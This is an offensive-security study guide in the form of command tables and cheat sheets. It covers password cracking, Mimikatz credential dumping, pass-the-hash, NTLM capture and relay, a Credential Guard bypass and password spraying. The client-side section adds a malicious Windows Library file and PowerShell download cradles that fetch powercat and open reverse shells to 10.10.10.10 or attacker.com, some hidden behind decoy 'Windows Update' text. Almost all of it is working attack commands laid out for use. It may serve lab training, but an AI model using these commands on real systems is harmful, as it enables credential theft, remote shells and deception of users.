| `python3 -c "print(62**10)"`                                              | Kali           | Keyspace calculation for a 10-character password                       |                                                              |
| `python3 -c "print(839299365868340224 / 9276300000)"`                     | Kali           | Calculation of time to crack a 10 character password with SHA-256 on GPU              |                                                              |

**Result:** Showing the difference between CPU and GPU speed in cracking hashes and the importance of password length.

---

#### 13.2.1.4 Mutating Wordlists

**Scenario:** Using rule-based attack to change (mutate) the wordlist and comply with the password policy (uppercase letters, numbers, special characters).

| Command                                                                           | Machine/server | Description                                                     |
| --------------------------------------------------------------------------------- | ---------- | ----------------------------------------------------------- |
| `mkdir passwordattacks`                                                           | Kali       | Create a directory to store the attack files                    |
| `cd passwordattacks`                                                              | Kali       | Change path to the passwordattacks directory                     |
| `head /usr/share/wordlists/rockyou.txt > demo.txt`                                | Kali       | Copy the first 10 lines of rockyou.txt to the demo.txt file                  |
| `sed -i '/^1/d' demo.txt`                                                         | Kali       | Remove lines starting with 1 from demo.txt              |
| `cat demo.txt`                                                                    | Kali       | Display the contents of the demo.txt file after editing                     |
| `echo \$1 > demo.rule`                                                            | Kali       | Create rule file to add "1" to the end of every password   |
| `hashcat -r demo.rule --stdout demo.txt`                                          | Kali       | Run Hashcat in debugging mode to display mutated passwords   |
| `cat demo1.rule`                                                                  | Kali       | Display the content of demo1.rule (two rule functions in one line)         |
| `hashcat -r demo1.rule --stdout demo.txt`                                         | Kali       | Running Hashcat with demo1.rule (combining rules sequentially)   |
| `cat demo2.rule`                                                                  | Kali       | Display the content of demo2.rule (two rule functions in separate lines)  |
| `hashcat -r demo2.rule --stdout demo.txt`                                         | Kali       | Running Hashcat with demo2.rule (separate use of each rule)    |
| `cat crackme.txt`                                                                 | Kali       | Display target MD5 hash for crack                                   |
| `cat demo3.rule`                                                                  | Kali       | Display demo3.rule content with multiple rules for password policy  |
| `hashcat -m 0 crackme.txt /usr/share/wordlists/rockyou.txt -r demo3.rule --force` | Kali       | Crack MD5 hash using rockyou.txt and rule file demo3.rule |
| `ls -la /usr/share/hashcat/rules/`                                                | Kali       | List default Hashcat rule files                        |

**Result:** Cracked `Computer123!` password which was not present in the original rockyou.txt.

---

#### 13.2.1.5 Cracking Methodology

**Scenario:** Introducing the five-step password cracking methodology (Extract → Format → Calculate → Prepare → Attack).

| Command                       | Machine/server | Description                 |
| ----------------------------- | ---------- | ----------------------- |
| `hash-identifier` or `hashid` | Kali       | Identify the type of hash algorithm |

**Note:** This is a theory section and not a specific instruction to implement, just an introduction to the methodology.

---

#### 13.2.1.6 Password Manager

**Scenario:** Extracting, converting and cracking the KeePass database file (.kdbx) to obtain the master password.

| Command                                                                                                                 | Machine/server          | Description                                                          |                                    |
| ----------------------------------------------------------------------------------------------------------------------- | ------------------- | ---------------------------------------------------------------- | ---------------------------------- |
| `Get-ChildItem -Path C:\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue`                                  | SALESWK01 (Windows) | Search for KeePass database files in the entire C drive                    |                                    |
| `keepass2john Database.kdbx > keepass.hash`                                                                             | Kali                | Convert the KeePass database file to crackable hash format with John/Hashcat |                                    |
| `cat keepass.hash`                                                                                                      | Kali                | Display the contents of the converted hash file                                 |                                    |
| `cat keepass.hash` (after editing)                                                                                       | Kali                | Display the hash after removing the "Database:" prefix.                          |                                    |
| `hashcat --help                                                                                                         | grep -i "KeePass"`  | Kali                                                             | Find the correct KeePass mode in Hashcat |
| `hashcat -m 13400 keepass.hash /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/rockyou-30000.rule --force` | Kali                | KeePass hash crack with mode 13400 and rockyou.txt with rule file        |                                    |

**Result:** Master password `qwertyuiop123!` was cracked and access to all saved passwords became possible.

---

#### 13.2.1.7 SSH Private Key Passphrase

**Scenario:** Crack SSH private key passphrase to access server without needing user password.

| Command                                                                       | Machine/server     | Description                                                |                                |
| ----------------------------------------------------------------------------- | -------------- | ------------------------------------------------------ | ------------------------------ |
| `cat note.txt`                                                                | Kali           | Display the contents of the note.txt file including the list of user passwords  |                                |
| `chmod 600 id_rsa`                                                            | Kali           | Set the correct permissions for the SSH private key                 |                                |
| `ssh -i id_rsa -p 2222 user@10.10.10.10`                                   | Kali           | Attempting SSH connection with private key (requires passphrase) |                                |
| `ssh2john id_rsa > ssh.hash`                                                  | Kali           | Convert SSH private key to crackable hash format             |                                |
| `cat ssh.hash`                                                                | Kali           | Display the converted hash of the SSH key                          |                                |
| `hashcat -h                                                                   | grep -i "ssh"` | Kali                                                   | Find the correct SSH mode in Hashcat |
| `cat ssh.rule`                                                                | Kali           | Display rule file content for SSH passphrase             |                                |
| `cat ssh.passwords`                                                           | Kali           | Display wordlist created from note.txt                   |                                |
| `hashcat -m 22921 ssh.hash ssh.passwords -r ssh.rule --force`                 | Kali           | Attempt to crack passphrase with Hashcat (failed)  |                                |
| `cat ssh.rule` (in John format)                                                 | Kali           | Display rule file in List.Rules:sshRules format for John  |                                |
| `sudo sh -c 'cat /home/kali/passwordattacks/ssh.rule >> /etc/john/john.conf'` | Kali           | Add rule to configuration file John                  |                                |
| `john --wordlist=ssh.passwords --rules=sshRules ssh.hash`                     | Kali           | Crack passphrase with John the Ripper                      |                                |

**Result:** Passphrase `Umbrella137!` was cracked and SSH connection established.

---



#### 13.2.1.8 Cracking NTLM

**Scenario:** Extracting and cracking NTLM hashes from Windows SAM database using Mimikatz.

| Command                                                                                                       | Machine/server                | Description                                               |                                 |
| ------------------------------------------------------------------------------------------------------------- | ------------------------- | ----------------------------------------------------- | ------------------------------- |
| `Get-LocalUser`                                                                                               | MARKETINGWK01 (Windows)   | Display the list of local system users                         |                                 |
| `cd C:\tools`                                                                                                 | MARKETINGWK01 (Windows)   | Change the path to the tools directory                         |                                 |
| `ls`                                                                                                          | MARKETINGWK01 (Windows)   | The list of files in the tools directory                |                                 |
| `.\mimikatz.exe`                                                                                              | MARKETINGWK01 (Windows)   | Mimikatz performance                                        |                                 |
| `privilege::debug`                                                                                            | Mimikatz at MARKETINGWK01 | Enable SeDebugPrivilege to access LSASS memory |                                 |
| `token::elevate`                                                                                              | Mimikatz at MARKETINGWK01 | Upgrade to SYSTEM level                                   |                                 |
| `lsadump::sam`                                                                                                | Mimikatz at MARKETINGWK01 | Extracting NTLM hashes from the SAM database                |                                 |
| `cat nelly.hash`                                                                                              | Kali                      | Display the extracted NTLM hash of user nelly                 |                                 |
| `hashcat --help                                                                                               | grep -i "ntlm"`           | Kali                                                  | Find the correct NTLM mode in Hashcat |
| `hashcat -m 1000 nelly.hash /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule --force` | Kali                      | Crack NTLM hash with mode 1000 and best66.rule                |                                 |

**Result:** Password `nicole1` for user nelly was cracked.

---

#### 13.2.1.9 Passing NTLM

**Scenario:** Using the Pass-the-Hash (PtH) technique to authenticate without cracking the NTLM hash.

| Command                                                                                                                   | Machine/server       | Description                                                           |
| ------------------------------------------------------------------------------------------------------------------------- | ---------------- | ----------------------------------------------------------------- |
| `smbclient \\\\10.10.10.10\\secrets -U Administrator --pw-nt-hash 7a38310ea6f0027ee955abed1762964b`                    | Kali             | Connect to SMB share using NTLM hash instead of text password     |
| `dir`                                                                                                                     | In smbclient     | The list of files in share                                      |
| `get secrets.txt`                                                                                                         | In smbclient     | Download the secrets.txt file                                           |
| `impacket-psexec -hashes 00000000000000000000000000000000:7a38310ea6f0027ee955abed1762964b Administrator@10.10.10.10`  | Kali             | Run psexec with the NTLM hash to get an interactive SYSTEM shell           |
| `hostname`                                                                                                                | In shell FILES02 | Display the hostnames of the target system                                          |
| `ipconfig`                                                                                                                | In shell FILES02 | Display the IP configuration of the target system                                       |
| `whoami`                                                                                                                  | In shell FILES02 | Show current user (nt authority\system)                            |
| `impacket-wmiexec -hashes 00000000000000000000000000000000:7a38310ea6f0027ee955abed1762964b Administrator@10.10.10.10` | Kali             | Run wmiexec with NTLM hash to get shell as Administrator |

**Result:** Full access to FILES02 using NTLM hash without cracking it.

---

#### 13.2.1.10 Cracking Net-NTLMv2

**Scenario:** Capturing and cracking Net-NTLMv2 hashes using Responder to force SMB authentication.

| Command                                                              | Machine/server            | Description                                                    |                                       |
| -------------------------------------------------------------------- | --------------------- | ---------------------------------------------------------- | ------------------------------------- |
| `nc 10.10.10.10 4444`                                             | Kali                  | Connect to bind shell on FILES01                            |                                       |
| `whoami`                                                             | In bind shell FILES01 | Show current user (files01\paul)                            |                                       |
| `net user paul`                                                      | In bind shell FILES01 | View user paul's information and join groups                |                                       |
| `ip a`                                                               | Kali                  | Display information about Kali network interfaces                           |                                       |
| `sudo responder -I tap0`                                             | Kali                  | Run Responder on tap0 interface to get Net-NTLMv2 hashes |                                       |
| `dir \\10.10.10.10\test`                                           | In bind shell FILES01 | Create an SMB request to the Responder to force authentication    |                                       |
| `cat paul.hash`                                                      | Kali                  | Store and display the captured Net-NTLMv2 hash                      |                                       |
| `hashcat -hh                                                         | grep -i "ntlm"`       | Kali                                                       | Finding the correct Net-NTLMv2 mode in Hashcat |
| `hashcat -m 5600 paul.hash /usr/share/wordlists/rockyou.txt --force` | Kali                  | Net-NTLMv2 hash crack with mode 5600                             |                                       |

**Result:** Password `123Password123` for user paul was cracked.

---

#### 13.2.1.11 Relaying Net-NTLMv2

**Scenario:** Relaying the Net-NTLMv2 hash to another system to run the code without cracking the hash.

| Command                                                                                                          | Machine/server            | Description                                                               |
| ---------------------------------------------------------------------------------------------------------------- | --------------------- | --------------------------------------------------------------------- |
| `impacket-ntlmrelayx --no-http-server -smb2support -t 10.10.10.10 -c "powershell -enc JABjAGwAaQBlAG4AdA..."` | Kali                  | Setup ntlmrelayx to relay hash to FILES02 by running reverse shell |
| `nc -nvlp 8080`                                                                                                  | Kali (another terminal)   | Setting up listener to receive reverse shell                         |
| `nc 10.10.10.10 5555`                                                                                         | Kali (another terminal)   | Connect to bind shell on FILES01                                       |
| `whoami`                                                                                                         | In bind shell FILES01 | Show current user (files01\files02admin)                               |
| `dir \\10.10.10.10\test`                                                                                       | In bind shell FILES01 | Create an SMB request that is relayed to FILES02                          |

**Result:** Reverse shell received from FILES02 with SYSTEM access without cracking the hash.

---

#### 13.2.1.12 Windows Credential Guard

**Scenario:** Checking Windows Credential Guard and bypassing it using Security Support Provider (SSP) injection to capture plaintext passwords.

| Command                                                                                      | Machine/server              | Description                                                        |
| -------------------------------------------------------------------------------------------- | ----------------------- | -------------------------------------------------------------- |
| `xfreerdp /u:"CORP\\Administrator" /p:"QWERTY123\!@#" /v:10.10.10.10 /dynamic-resolution` | Kali                    | RDP connection to WS01 as domain Administrator          |
| `cd C:\tools\mimikatz\`                                                                      | WS01 (Windows)   | Redirect to the Mimikatz directory                               |
| `.\mimikatz.exe`                                                                             | WS01 (Windows)   | Mimikatz performance                                                 |
| `privilege::debug`                                                                           | Mimikatz in WS01 | Enable SeDebugPrivilege                                     |
| `sekurlsa::logonpasswords`                                                                   | Mimikatz in WS01 | Extract cached NTLM hashes (Credential Guard disabled)   |
| `xfreerdp /u:"CORP\\Administrator" /p:"QWERTY123\!@#" /v:10.10.10.10 /dynamic-resolution` | Kali                    | RDP connection to WS01 (with Credential Guard enabled)            |
| `Get-ComputerInfo`                                                                           | WS01 (Windows)   | Display system information including Credential Guard status                |
| `cd C:\tools\mimikatz\`                                                                      | WS01 (Windows)   | Redirect to the Mimikatz directory                               |
| `.\mimikatz.exe`                                                                             | WS01 (Windows)   | Mimikatz performance                                                 |
| `privilege::debug`                                                                           | Mimikatz in WS01 | Enable SeDebugPrivilege                                     |
| `sekurlsa::logonpasswords`                                                                   | Mimikatz in WS01 | Attempt to extract hashes (the hashes are encrypted by LSAISO) |
| `misc::memssp`                                                                               | Mimikatz in WS01 | Malicious SSP injection into LSASS to capture plaintext ciphers            |
| `xfreerdp /u:"CORP\\Administrator" /p:"QWERTY123\!@#" /v:10.10.10.10 /dynamic-resolution` | Kali                    | Reconnect RDP to trigger authentication and get password          |
| `type C:\Windows\System32\mimilsa.log`                                                       | WS01 (Windows)   | Display plaintext passwords captured by malicious SSP            |

**Result:** Plaintext password `QWERTY123!@#` for CORP\Administrator is taken, Credential Guard bypassed.

---


## 13.3 Attack 1: SSH Brute Force (non-standard port)
**🎯 When used:** You have an SSH on a strange port (eg 2222) and you have a username.

| Step | Where to run it? | What order do you give?                                                                      | Why (simple)                                                    |
| ---- | -------------- | ---------------------------------------------------------------------------------- | -------------------------------------------------------------- |
| 1    | Kali           | `sudo nmap -sV -p 2222 10.10.10.10`                                             | "Check whether port 2222 is really SSH or not"                         |
| 2    | Kali           | `cd /usr/share/wordlists/`                                                         | "Go to where the list of passwords is"                                 |
| 3    | Kali           | `sudo gzip -d rockyou.txt.gz`                                                      | "Unzip the password file"                         |
| 4    | Kali           | `hydra -l user -P /usr/share/wordlists/rockyou.txt -s 2222 ssh://10.10.10.10` | "Go test the passwords one by one for user user on port 2222" |

---

## 13.4 Attack 2: RDP Password Spraying
**🎯 When used:** You have a username list and a specific password. Do you want to see which users have that password?

| Step | Where to run it? | What order do you give?                                                                                    | Why (simple)                                         |
| ---- | -------------- | ------------------------------------------------------------------------------------------------ | --------------------------------------------------- |
| 1    | Kali           | `echo -e "daniel\njustin" \| sudo tee -a /usr/share/wordlists/dirb/others/names.txt`             | "Write the names of the users in a file"                  |
| 2    | Kali           | `hydra -L /usr/share/wordlists/dirb/others/names.txt -p "SuperS3cure1337#" rdp://10.10.10.10` | "Test this fixed password for all users on RDP" |

---

## 13.5 Attack 3: HTTP POST Login Form
**🎯 When used:** You have a web login page (like TinyFileManager) and you want to find its password.

| Step | Where to run it? | What order do you give?                                                                                                                                  | Why (simple)                                                                             |
| ---- | -------------- | ---------------------------------------------------------------------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------- |
| 1    | Kali           | (Make a wrong login with Burp Suite and see what error message comes)                                                                                  | "Understand what the site says when the password is wrong"                                                |
| 2    | Kali           | `hydra -l user -P /usr/share/wordlists/rockyou.txt 10.10.10.10 http-post-form "/index.php:fm_usr=user&fm_pwd=^PASS^:Login failed. Invalid"` | "Go test the passwords in the login form. There is no `Login failed` anywhere, that means the password is correct!" |

---

## 13.6 Attack 4: Cracking the hash with Hashcat (example SHA-256)
**🎯 When used:** You have a text hash and you want to find its original password.

| Step | Where to run it? | What order do you give?                                                                                                                 | Why (simple)                                   |
| ---- | -------------- | ----------------------------------------------------------------------------------------------------------------------------- | --------------------------------------------- |
| 1    | Kali           | `hash-identifier`<br>`hashid -m '<hash>'`<br>`haiti '<hash>'`                                                                 | "Find out what kind of hash this is (MD5, SHA256, NTLM...)" |
| 2    | Kali           | `hashcat -b`                                                                                                                  | "See how fast your computer can crack"    |
| 3    | Kali           | `hashcat -m 1400 hash.txt /usr/share/wordlists/rockyou.txt --force`<br><br>`hashcat -m <mode> hashes.txt wordlist.txt -D 1,2` | "Go try the SHA-256 hash with a list of passwords" |
---

## 13.7 Attack 5: Mutating Wordlists (Rule-based Attack)
**🎯 When used:** The password in the list is not simple, but it is similar (for example, `computer` → `Computer123!`)

| Step | Where to run it? | What order do you give?                                                                     | Why (simple)                                         |
| ---- | -------------- | --------------------------------------------------------------------------------- | --------------------------------------------------- |
| 1    | Kali           | `echo \$1 > demo.rule`                                                            | "Write a rule: add 1 to the end of every password" |
| 2    | Kali           | `hashcat -r demo.rule --stdout demo.txt`                                          | "See how passwords change"                    |
| 3    | Kali           | `hashcat -m 0 crackme.txt /usr/share/wordlists/rockyou.txt -r demo3.rule --force` | "Go crack the MD5 hash with these modified rules"    |

---

## 13.8 Attack 6: KeePass Master Password Cracking
**🎯 When used:** You found the `.kdbx` file (KeePass database) but you don't have the password.

| Step | Where to run it? | What order do you give?                                                                                                           | Why (simple)                         |
| ---- | -------------- | ----------------------------------------------------------------------------------------------------------------------- | ----------------------------------- |
| 1    | Windows is hacked  | `Get-ChildItem -Path C:\ -Include *.kdbx -File -Recurse`                                                                | "Look for the KeePass file"           |
| 2    | Kali           | `keepass2john Database.kdbx > keepass.hash`                                                                             | "Convert KeePass file to hash"    |
| 3    | Kali           | `cat keepass.hash` → remove prefix `Database:`                                                                             | "Just keep the hash part"            |
| 4    | Kali           | `hashcat -m 13400 keepass.hash /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/rockyou-30000.rule --force` | "Go find the original KeePass password" |

---

## 13.9 Attack 7: SSH Private Key Passphrase Cracking
**🎯 When used:** You have a private key `id_rsa`, but when you type `ssh`, it asks you for a password (passphrase).

| Step | Where to run it? | What order do you give?                                             | Why (simple)                               |
| ---- | -------------- | --------------------------------------------------------- | ----------------------------------------- |
| 1    | Kali           | `ssh -i id_rsa -p 2222 user@10.10.10.10`               | "Try to see if it wants a password key or not" |
| 2    | Kali           | `ssh2john id_rsa > ssh.hash`                              | "Convert SSH key to crackable hash"     |
| 3    | Kali           | `john --wordlist=ssh.passwords --rules=sshRules ssh.hash` | "Go find the key passphrase"          |
| 4    | Kali           | `ssh -i id_rsa -p 2222 user@10.10.10.10`               | "Now that you have the passphrase, log in."     |

---

## 13.10 Attack 8: NTLM Hash Dump with Mimikatz
**🎯 When it is used:** You have access to Windows and you want to extract user password hashes.

| Step | Where to run it? | What order do you give?                                                                                                 | Why (simple)                                          |
| ---- | -------------- | ------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------- |
| 1    | Windows         | `Get-LocalUser`                                                                                               | "See what users are on the system"                    |
| 2    | Windows         | `.\mimikatz.exe`                                                                                              | "Open Mimikatz"                                 |
| 3    | Inside Mimikatz  | `privilege::debug`                                                                                            | "Get debug access so you can look at system memory" |
| 4    | Inside Mimikatz  | `token::elevate`                                                                                              | "Go to SYSTEM mode"                                |
| 5    | Inside Mimikatz  | `lsadump::sam`                                                                                                | "Extract NTLM hashes from SAM file"               |
| 6    | Kali           | `hashcat -m 1000 nelly.hash /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best66.rule --force` | "crack the NTLM hash"                                  |

---

## 13.11 Attack 9: Pass-the-Hash (no crack!)
**🎯 When used:** You have NTLM hash but don't want/can't crack it. You enter directly with the hash.

| Step | Where to run it? | What order do you give? | Why (simple) |
| ---- | -------------- | ------------------------------------------------------------------------------------------------------------------------ | ---------------------------------------------------------- |
| 1    | Kali | `smbclient \\\\10.10.10.10\\secrets -U Administrator --pw-nt-hash 7a38310ea6f0027ee955abed1762964b` | "Connect to Fileshare with NTLM hash, without knowing the password" |
| 2    | Kali | `impacket-psexec -hashes 00000000000000000000000000000000:7a38310ea6f0027ee955abed1762964b Administrator@10.10.10.10` | "With the same hash, get a SYSTEM shell on that computer" |

---

## 13.12 Attack 10: Net-NTLMv2 Capture with Responder
**🎯 When it is used:** You are in the internal network and you want to get the password of another user when they connect to you.

| Step | Where to run it? | What order do you give?                                                        | Why (simple)                                          |
| ---- | -------------- | -------------------------------------------------------------------- | ---------------------------------------------------- |
| 1    | Kali           | `ip a`                                                               | "See what IP Kali is in the internal network"                    |
| 2    | Kali           | `sudo responder -I tap0`                                             | "Listen so that when someone wants to connect with you, get their hash" |
| 3    | The victim's car   | `dir \\10.10.10.10\test`                                           | "Send a fake request so that Responder gets the hash"     |
| 4    | Kali           | `cat paul.hash`                                                      | "View the captured hash"                               |
| 5    | Kali           | `hashcat -m 5600 paul.hash /usr/share/wordlists/rockyou.txt --force` | "Crack the Net-NTLMv2 hash"                            |

---

## 13.13 Attack 11: Net-NTLMv2 Relay (no crack!)
**🎯 When used:** You want to pass the received hash directly to another computer and execute code there.

| Step | Where to run it?      | What order do you give?                                                                                  | Why (simple)                                                          |
| ---- | ------------------- | ---------------------------------------------------------------------------------------------- | -------------------------------------------------------------------- |
| 1    | Kali                | `impacket-ntlmrelayx --no-http-server -smb2support -t 10.10.10.10 -c "powershell -enc ..."` | "Any SMB hash you got, send it to 10.10.10.10 and run powershell there" |
| 2    | Cali (another terminal) | `nc -nvlp 8080`                                                                                | "Listen for reverse shell"                                      |
| 3    | The victim's car        | `dir \\10.10.10.10\test`                                                                     | "Send a request so that the hash is railed"                                      |
| 4    | Kali                | `whoami` (in new shell)                                                                         | "Check if you got SYSTEM or not!"                                          |

---

## 13.14 Attack 12: Bypassing Credential Guard with SSP Injection
**🎯 When used:** Mimikatz cannot hash because Credential Guard is on. You must get a plaintext password.

| Step | Where to run it? | What order do you give?                                                           | Why (simple)                                                    |
| ---- | -------------- | ----------------------------------------------------------------------- | -------------------------------------------------------------- |
| 1    | Windows         | `Get-ComputerInfo`                                                      | "Check whether Credential Guard is on or not"                           |
| 2    | Windows         | `.\mimikatz.exe`                                                        | "Open Mimikatz"                                           |
| 3    | Inside Mimikatz  | `privilege::debug`                                                      | "Get debug access"                                            |
| 4    | Inside Mimikatz  | `sekurlsa::logonpasswords`                                              | "Try to get hash (if not, it means CG is on)"                  |
| 5    | Inside Mimikatz  | `misc::memssp`                                                          | "Install a spy program in the system memory that writes passwords" |
| 6    | Kali           | `xfreerdp /u:"CORP\Administrator" /p:"QWERTY123\!@#" /v:10.10.10.10` | "RDP one more time so that the system writes your password in the file"       |
| 7    | Windows         | `type C:\Windows\System32\mimilsa.log`                                  | "Read the spy file and get the plaintext password!"               |

---

## 13.15 Quick checklist table

| If this were the case | Go to |
|------------------|----------|
| You have SSH/RDP/HTTP access and username | **Hydra Brute Force** |
| You found the `.kdbx` file | **keepass2john → Hashcat** |
| The `id_rsa` file asks for a password | **ssh2john → John** |
| You have MD5/SHA/NTLM hash | **Hashcat/John** |
| You have access to Windows | **Mimikatz (lsadump::sam)** |
| You don't want to crack, just enter | **Pass-the-Hash (psexec)** |
| You are in the internal network | **Responder → Net-NTLMv2** |
| You want to rail the hash | **ntlmrelayx** |
| Credential Guard is on | **Mimikatz misc::memssp** |




## 13.16 The Golden Rules of Password Attack

```text
1. Before any attempt, read the Policy:
   net accounts (Windows/domain)
   nxc smb $IP -u user -p pass --pass-pol
   chage -l user (Linux)
2. Test the Lockout Threshold with a calculated number of: (Threshold / 2) attempts, then interrupt.
3. First Credential Reuse, then Brute Force. Leaked passwords are often reused.
4. Spraying with one password and all users, not one user and all passwords.
5. Consider the 4625 (Failed Logon) logs; Coordinate in the real environment.
```

```bash
# ── Network Services ──────────────────────────────
hydra -l admin -P rockyou.txt ssh://$IP -t 4 -f -V
hydra -L users.txt -p 'Summer2025!' rdp://$IP -t 1 -W 3 -f
hydra -L users.txt -P rockyou.txt $IP http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect" -t 8
hydra -L users.txt -p 'Pass' ftp://$IP
medusa -h $IP -U users.txt -P rockyou.txt -M ssh -t 4
nxc smb $IP -u users.txt -p passwords.txt --continue-on-success
nxc winrm $IP -u users.txt -p 'Pass' --continue-on-success
nxc ldap $IP -u users.txt -p 'Pass' --continue-on-success
nxc mssql $IP -u sa -p passwords.txt --local-auth

# ── Kerberos ──────────────────────────────────────
kerbrute passwordspray -d corp.local --dc $DC users.txt 'Winter2025!' --delay 1s
impacket-GetNPUsers corp.local/ -dc-ip $DC -usersfile users.txt -no-pass

# ── SSH Key ───────────────────────────────────────
ssh-keygen -y -f id_rsa > id_rsa.pub     # Public key extraction
ssh2john id_rsa > id_rsa.hash && john id_rsa.hash --wordlist=rockyou.txt
# Use the key
chmod 600 id_rsa && ssh -i id_rsa user@$IP
```

## 13.17 Common default credentials

| Service | Combinations |
|---|---|
| Tomcat Manager | `tomcat:s3cret`, `admin:admin`, `manager:manager` |
| Jenkins | `admin:admin`, `jenkins:jenkins` |
| Grafana | `admin:admin` |
| RabbitMQ | `guest:guest` |
| Elasticsearch | No Auth |
| Redis | No Auth |
| MongoDB | No Auth |
| CouchDB | `admin:password` |
| Portainer | `admin:tryportainer` |
| Webmin | `root:root` |
| Router/IoT | `admin:admin`, `admin:password`, `root:root` |
| MSSQL | `sa:sa`, `sa:Password123` |
| MySQL | `root:` (empty), `root:root` |
| PostgreSQL | `postgres:postgres` |
| VNC | without password |

## 13.18 Creating a targeted Wordlist

```bash
# From the site
cewl -d 3 -m 6 --with-numbers -w site_words.txt http://$IP
# From organizational names and patterns
username-anarchy --input-file names.txt --select-format first.last,flast,lastf > users.txt
# Mutation rules
hashcat --stdout base.txt -r /usr/share/hashcat/rules/best64.rule > mutated.txt
# Combination of year/chapter/sign
printf 'Summer2025!\nWinter2025!\nCorp@2025\n' >> candidates.txt
```

```text
# Common organizational patterns
CompanyName + Year + !        → Corp2025!
Season + Year + !             → Summer2025!
Password + Number             → Password123
Welcome + Number + !          → Welcome1!
Location + Year               → Tehran1404
```

## 13.19 Password Manager and encrypted files

```bash
# KeePass
keepass2john database.kdbx > keepass.hash
hashcat -m 13400 keepass.hash rockyou.txt
# 7-Zip / RAR / ZIP
7z2john.pl archive.7z > 7z.hash && hashcat -m 11600 7z.hash rockyou.txt
rar2john archive.rar > rar.hash && hashcat -m 13000 rar.hash rockyou.txt
zip2john archive.zip > zip.hash && hashcat -m 17200 zip.hash rockyou.txt
# Office / PDF
office2john.py doc.docx > office.hash && hashcat -m 9600 office.hash rockyou.txt
pdf2john.pl file.pdf > pdf.hash && hashcat -m 10500 pdf.hash rockyou.txt
```

**Note:** If you have fast hash (NTLM/MD5), first check `--show` and previous cracks; Many of the passwords in rainbow tables are public.


# 14. Client-Side Attacks and AV Evasion

## 14.1 config.Library-ms

### 14.1.1 The XML structure of the Library file

Library files consist of three main parts and are written as **XML**:

1. Library general information

2. Library properties

3. Library locations

XML and Library Description Version

```xml
<?xml version="1.0" encoding="UTF-8"?> <libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library"> </libraryDescription>
```


Name and Version Tags of the Library
```xml
<name>@windows.storage.dll,-34582</name>
<version>6</version>
```

Configuration for Navigation Bar Pinning and Icon
```xml
<isLibraryPinned>true</isLibraryPinned>
<iconReference>imageres.dll,-1003</iconReference>
```

templateInfo and folderType tags
```xml
<templateInfo>
<folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
</templateInfo>
```


**Connect to WebDAV**

In the **searchConnectorDescriptionList** section, we specify the remote storage location and enter our WebDAV address:
templateInfo and folderType tags
```xml
<searchConnectorDescriptionList> <searchConnectorDescription> <isDefaultSaveLocation>true</isDefaultSaveLocation> <isSupported>false</isSupported> <simpleLocation> <url>http://10.10.10.10</url> </simpleLocation> </searchConnectorDescription> </searchConnectorDescriptionList>
```

**Listing 16 – Connecting to WebDAV**

The entire final XML code is as follows:
Windows Library code for connecting to our WebDAV Share
```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
<name>@windows.storage.dll,-34582</name>
<version>6</version>
<isLibraryPinned>true</isLibraryPinned>
<iconReference>imageres.dll,-1003</iconReference>
<templateInfo>
<folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
</templateInfo>
<searchConnectorDescriptionList>
<searchConnectorDescription>
<isDefaultSaveLocation>true</isDefaultSaveLocation>
<isSupported>false</isSupported>
<simpleLocation>
<url>http://10.10.10.10</url>
</simpleLocation>
</searchConnectorDescription>
</searchConnectorDescriptionList>
</libraryDescription>
```


## 14.2 automatic_configuration.lnk

PowerShell Download Cradle and PowerCat Reverse Shell Execution

```powershell
powershell.exe -c "IEX(New-Object System.Net.WebClient).DownloadString('http://10.10.10.10:8000/powercat.ps1');
powercat -c 10.10.10.10 -p 1234 -e powershell"
```


---
powershell.exe -c "secret_command; normal_command"

### 14.2.1 Practical example


```powershell
powershell.exe -c "IEX(New-Object System.Net.WebClient).DownloadString('http://10.10.10.10:8000/powercat.ps1');powercat -c 10.10.10.10 -p 4444 -e powershell; echo 'Configuration completed successfully'"
```

#### 14.2.1.1 Use delimiters for hiding

Windows supports these characters as separators on the command line:

- `&` - execution of the next command

- `|` - Pipe

- `&&` - conditional execution

- `;` - Delimiter in PowerShell

- `#` - Comment in PowerShell


#### 14.2.1.2 The main trick


```cmd
powershell.exe -c "IEX(New-Object System.Net.WebClient).DownloadString('http://attacker.com/payload.ps1');Start-Process calc.exe;#"
```

or using the comment:

```cmd
cmd.exe /c "malicious_command & echo System Check Completed #"
```



example:
```powershell
powershell.exe -c "IEX(New-Object System.Net.WebClient).DownloadString('http://10.10.10.10/powercat.ps1');powercat -c 10.10.10.10 -p 4444 -e powershell; Start-Process notepad.exe; echo 'Windows Update Configuration Tool v2.1' # This tool configures automatic updates and system optimization settings according to corporate policy. Please do not modify."
```

---

python3 -m http.server 8000
nc -nvlp 4444

[^1]: sudo apt install freerdp3-x11 -y


## 14.3 Scenario 1 – EXE Injection with Shellter

1. [find an app.exe](#payload-engineering)
2. [Shellter](#shellter)
3. [ftp](#file-transfer)
4. [msfconsole](#metasploit) => connection

## 14.4 Scenario 2 – PowerShell Payload with Veil

1. [Veil](#veil-framework) => generate `powershell/meterpreter/rev_tcp.py`
2. [ftp](#file-transfer)
3. [msfconsole](#metasploit) => connection

---

## 14.5 Red Team / AV Evasion Flow Cheat Sheet (All-in-One)

```
Start
 ↓
File?
 ├── Yes → Analyze
 └── No → Generate Payload
```

---

### 14.5.1 File Analysis Path

```
File
 ↓
Static Analysis
```

- hex / binary:
    → Signature-based Detection

- hash:
    → Signature-based Detection


```
Known malware?
 ├── Yes → Signature match
 └── No
      ↓
   Detection type?
   ├── Heuristic → code pattern
   ├── Behavioral → sandbox
   └── ML → advanced detection
```

- Help tools:
    → SecOps teams


```
Need deeper analysis?
 ├── Yes → Sandbox / Behavior
 └── No → Done
```

---

### 14.5.2 Detection Bypass

```
Detected by AV?
 ├── Yes
 │    ↓
 │  Where?
 │  ├── Disk → On-Disk Evasion
 │  └── Memory → In-Memory Evasion
 │
 └── No → Use as is
```

#### 14.5.2.1 On-Disk Evasion

```
On Disk
 ↓
Choose method:
 ├── Packer → UPX
 ├── Obfuscation
